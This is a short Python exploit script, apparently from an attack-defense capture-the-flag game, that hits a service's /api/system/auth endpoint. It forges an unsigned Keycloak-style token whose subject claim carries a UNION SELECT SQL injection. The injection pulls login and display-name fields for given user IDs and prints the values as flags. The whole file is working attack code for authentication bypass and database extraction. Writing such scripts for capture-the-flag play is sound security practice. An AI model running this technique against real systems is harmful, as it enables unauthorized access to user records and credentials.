#!/usr/bin/env python3
import base64
import json
import sys

import requests

from common import PORT, get_attack_data


def compact_b64url(value) -> str:
    raw = json.dumps(value, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def exploit_sqli(base: str, user_id):
    subject = (
        "' UNION SELECT 1, login, display_name "
        f"FROM users WHERE user_id={int(user_id)}-- -"
    )
    assertion = ".".join(
        (
            compact_b64url({}),
            compact_b64url({"exp": 4102444800, "sub": subject}),
            "",
        )
    )
    response = requests.post(
        f"{base}/api/system/auth",
        json={"authType": "keycloak", "keyCloakAccessToken": assertion},
        timeout=10,
    )
    if response.status_code != 200:
        return None
    data = response.json()
    return (data.get("user") or {}).get("displayName")


def main():
    if len(sys.argv) < 2:
        print("usage: sqli.py <target_host> [user_id ...]", file=sys.stderr)
        return 2
    target = sys.argv[1]
    base = f"http://{target}:{PORT}"
    if len(sys.argv) > 2:
        user_ids = sys.argv[2:]
    else:
        user_ids = [
            entry["user_id"]
            for entry in get_attack_data(target)
            if entry.get("user_id") is not None
        ]
    if not user_ids:
        print("no user_id values in attack data", file=sys.stderr)
        return 1
    for user_id in user_ids:
        flag = exploit_sqli(base, user_id)
        if flag:
            print(flag)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
